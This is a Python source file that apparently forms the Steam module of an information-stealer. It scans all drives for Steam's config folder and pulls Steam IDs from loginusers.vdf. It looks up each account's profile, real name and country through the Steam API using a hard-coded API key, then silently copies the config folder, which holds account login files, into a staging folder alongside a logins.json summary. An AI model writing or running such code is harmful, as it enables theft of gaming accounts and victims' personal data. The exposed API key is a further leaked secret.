import os, shutil, win32api, re, json
from requests import get
from datetime import datetime
from pythoncom import CoInitialize


#3324D9923DD5D196F63E02160C36F20D


class Steam:
    def __init__(self, mainTempPath) -> None:
        self.folderPath = mainTempPath + "/Steam"
        self.paths = map(lambda drive: drive + "Program Files (x86)" + "\\Steam" + "\\config", Steam.getDrives())
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...


    def start(self):
        CoInitialize()
        count = 0
        for path in self.paths:
            if self.getDataAndConfig(path): count += 1
        return count
        


    @staticmethod
    def getDrives():
        drives = win32api.GetLogicalDriveStrings()
        drives = drives.split('\000')[:-1]
        return drives


    def getDataAndConfig(self, profilepath):
        try:
            loginuserspath = os.path.join(profilepath, "loginusers.vdf")
            with open(loginuserspath, "r", encoding="utf-8", errors="ignore") as file:
                results = []
                ids = re.findall(r"7656\d{13}", file.read())
                for steamId in ids:
                    try:
                        url1 = "https://api.steampowered.com/ISteamUser/GetPlayerSummaries/v0002/?key=440D7F4D810EF9298D25EDDF37C1F902&steamids=" + steamId
                        url2 = "https://api.steampowered.com/IPlayerService/GetSteamLevel/v1/?key=440D7F4D810EF9298D25EDDF37C1F902&steamid=" + steamId
                        response = get(url1).json()
                        response2 = get(url2).json()
                        player_level = response2["response"]["player_level"]
                        player_data = response["response"]["players"][0]
                        name = player_data["personaname"]
                        profileLink = player_data["profileurl"]
                        avatarLink = player_data["avatarfull"]
                        if "realname" in player_data:
                            realName = player_data["realname"]
                        else:realName = "None"
                        createTime = str(datetime.fromtimestamp(player_data["timecreated"]))[:-9]
                        if "loccountrycode" in player_data:
                            country = player_data['loccountrycode']
                        else: country = "Unknown"              
                        results.append({
                            'name': name,
                            'link': profileLink,
                            'avatar': avatarLink,
                            'real_name': realName,
                            'create_time': createTime,
                            'country': country
                        })
                    except:
                        ...
            shutil.copytree(profilepath, self.folderPath + "/config")
            json.dump(results, open(self.folderPath + "/logins.json", 'w', encoding='utf-8'), indent=4, ensure_ascii=False)     
            return True       
        except: 
            return False







if __name__ == "__main__":
    steam = Steam("browsercheck")